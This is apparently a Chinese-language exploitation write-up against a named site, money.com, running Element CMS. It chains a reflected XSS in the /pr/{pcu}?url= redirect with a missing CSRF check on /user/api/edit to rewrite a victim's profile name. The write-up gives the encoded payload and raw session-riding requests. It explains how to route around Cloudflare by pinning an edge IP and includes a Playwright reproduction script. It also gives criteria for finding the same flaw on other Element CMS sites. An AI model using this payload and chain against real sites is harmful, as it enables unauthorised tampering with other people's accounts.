# Element CMS /user/api/edit 无 CSRF/来源校验 → 同源注入页会话骑乘持久化改写姓名

## 漏洞形态
- 写接口：`POST https://<host>/user/api/edit`，body `{"firstName":"...","lastName":"..."}`
- 鉴权：仅 Cookie `__mut`（HttpOnly，URL 编码双引号包裹的 HS256 JWT）。服务端**不要求任何 CSRF token，也不校验 Origin/Referer**。
- HttpOnly 不影响 CSRF：浏览器照样随请求自动带上。
- 身份来源：只取 `__mut` payload 的 basic.uid/email；body 里塞 uid/email 一律被忽略（见 kb 866 的双账号矩阵）。
- 前提：需要一个**同源**（money.com 下）JS 执行原语把请求发出去。本目标用 `/pr/{pcu}?url=` 反射输出编码缺失（kb 614）：模板形如 `var url = "<反射值>" || "default"; self.location.href = url;`，闭合引号即可执行任意脚本，`throw 0;//` 阻断跳转。

## 复现步骤

### 0. 通道
目标前置 Cloudflare，走 CloudFront 边缘并保持真实 SNI/Host：

```bash
curl -sS --noproxy '*' --resolve money.com:443:13.33.67.115 \
  'https://money.com/' -o /dev/null -w '%{http_code}\n'
# 期望 200；若本机系统代理不放行，务必 --noproxy '*'，否则会被拉回 CF 撞 challenge
```

Playwright/Chromium 等价写法：

```
--host-resolver-rules=MAP money.com 13.33.67.115
```

### 1. 构造注入页（受害者零交互，页面加载即执行）

```
GET /pr/2?url=x%22%3B%28function%28%29%7B
   fetch%28%22%2Fuser%2Fapi%2Fedit%22%2C%7B
     method%3A%22POST%22%2Ccredentials%3A%22include%22%2C
     headers%3A%7B%22Content-Type%22%3A%22application%2Fjson%22%7D%2C
     body%3AJSON.stringify%28%7BfirstName%3A%22zzRide1%22%2ClastName%3A%22zz%22%7D%29
   %7D%29%7D%29%28%29%3Bthrow%200%3B%2F%2F HTTP/2
Host: money.com
Cookie: __mut=<victim HttpOnly JWT>（浏览器自动携带）
```

解码后等价于：

```js
x";(function(){
  fetch("/user/api/edit",{
    method:"POST",
    credentials:"include",
    headers:{"Content-Type":"application/json"},
    body:JSON.stringify({firstName:"zzRide1",lastName:"zz"})
  })
})();throw 0;//
```

`throw 0;//` 用于阻断模板后续的 `self.location.href = url`。

### 2. 骑乘读 —— 证明身份是受害者

```http
POST /user/api/whoami HTTP/2
Host: money.com
Cookie: __mut=<victim>
```
```json
HTTP 200 {"status":"success","data":{"email":"<victim>","firstName":null,"lastName":null,"uid":"<uid>","jti":"..."}}
```

### 3. 骑乘写

```http
POST /user/api/edit HTTP/2
Host: money.com
Cookie: __mut=<victim>
Content-Type: application/json

{"firstName":"zzRide1","lastName":"zz"}
```
```json
HTTP 200 {"status":"success","data":{"email":"<victim>","firstName":"zzRide1","lastName":"zz","uid":"<uid>","jti":"..."}}
```

### 4. 持久性复核（关键，别只看回显）

```http
POST /user/api/signin HTTP/2
Host: money.com
Content-Type: application/json

{"email":"<victim>","password":"<victim password>"}
```
```json
HTTP 200 {"status":"success","data":{"email":"<victim>","firstName":"zzRide1","lastName":"zz","uid":"<uid>","jti":"<新 jti>"}}
```
新 jti + 新姓名 ⇒ 落库持久，不是响应层伪造。

### 5. 阴性对照

```
GET /pr/2?url=https://example.com/   (无注入)
```
页面正常 302/跳转到 `https://example.com/?jump_from_embed=true&pcuid=2...`，Playwright 记录 **0 条** `/user/api/` 请求。若不是 0，说明是脚本在直连而非骑乘，结论不成立。

## 影响上限（边界实测）
| 动作 | 结果 |
|---|---|
| edit 带 `email=<另一邮箱>` | 被忽略，回显与事后 signin 仍是原邮箱 |
| edit 带 `uid=<另一账号>` | 被忽略（wb 866） |
| change_password 不带 oldPassword | 200 fail `Old Password and New Password are required` |
| change_password oldPassword 错误 | 200 fail `password is invalid` |
| forget_password / signup_active | 服务端强制 reCAPTCHA v3 |

结论：会话骑乘**止于资料篡改**，不能改密/换绑/接管账号。若目标是"植入全站 iframe"，这条链只能作为页面内可控 JS 执行后的辅助动作，不能独立提权。

## 复现脚本骨架（Playwright）

```python
import asyncio
from playwright.async_api import async_playwright

MAL = 'x%22%3B%28function%28%29%7Bfetch%28%22%2Fuser%2Fapi%2Fwhoami%22%2C%7Bmethod%3A%22POST%22%2Ccredentials%3A%22include%22%7D%29.then%28r%3D%3Er.json%28%29%29.then%28j%3D%3Ewindow.__ride%3Dj%29%7D%29%28%29%3Bthrow%200%3B%2F%2F'
URL = f'https://money.com/pr/2?url={MAL}'

async def main(victim_cookie):
    async with async_playwright() as p:
        b = await p.chromium.launch(args=[
            '--host-resolver-rules=MAP money.com 13.33.67.115'])
        ctx = await b.new_context()
        # HttpOnly __mut 只能由 context 注入，页面 JS 读不到也伪造不了
        await ctx.add_cookies([{'name': '__mut', 'value': victim_cookie,
                                'domain': 'money.com', 'path': '/', 'httpOnly': True,
                                'secure': True}])
        pg = await ctx.new_page()
        reqs = []
        pg.on('request', lambda r: reqs.append(r.url) if '/user/api/' in r.url else None)
        await pg.goto(URL, wait_until='domcontentloaded')
        await pg.wait_for_timeout(3000)
        print('ride =', await pg.evaluate('window.__ride'))
        print('api reqs =', reqs)

asyncio.run(main('<victim __mut value>'))
```

## 通用判据（搬到同类 Element CMS 站点）
1. 响应头 `x-powered-by: Element` + `nginx` ⇒ 同一用户服务族，先读 kb 866/634/629 拿接口契约。
2. `/user/api/edit`、`/user/api/change_password` 全 POST+JSON、只认 `__mut` ⇒ 大概率无 CSRF token。
3. 真正决定能否利用的是**是否存在同源 JS 执行原语**；纯跨站 `fetch` 打 JSON 接口会触发 CORS 预检，本链未验证该路径。
4. 验收必须是"骑乘读 → 骑乘写 → 新会话复核 → 阴性对照"四件套，缺一不可。
